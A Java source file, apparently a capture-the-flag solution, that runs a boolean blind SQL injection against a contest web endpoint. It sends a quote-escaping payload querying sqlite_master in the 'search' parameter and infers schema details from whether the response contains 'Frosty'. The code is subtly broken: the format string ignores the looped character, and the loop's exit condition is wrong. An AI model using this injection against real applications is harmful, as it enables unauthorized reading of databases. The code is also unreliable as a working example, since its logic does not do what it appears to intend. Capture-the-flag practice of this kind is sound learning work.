package org.konstantinafonin.hackthebank.year2024.door8;

import org.konstantinafonin.hackthebank.year2024.common.HttpCalls;

import java.util.HashMap;
import java.util.Map;

public class ColumnNamePicklock {
    public static void main(String[] args) throws Exception {

        char character = 'a';

        String response;

        do {
            Map<String, String> params = new HashMap<>();
            String value = String.format("' AND 0 < (select count(*) from sqlite_master where name = 'news' AND sql glob 'CREATE* headline TEXT*NUMBER*');--", character);
            params.put("search", value);

            System.out.println("trying " + character);

            response = HttpCalls.callEndpoint("http://santasonion.norwayeast.azurecontainer.io:4269/news", "GET", params);

            System.out.println(response);

            character++;
        } while (!response.contains("Frosty") || character == 'z' + 1);

        System.out.println((char)(character-1));
    }
}
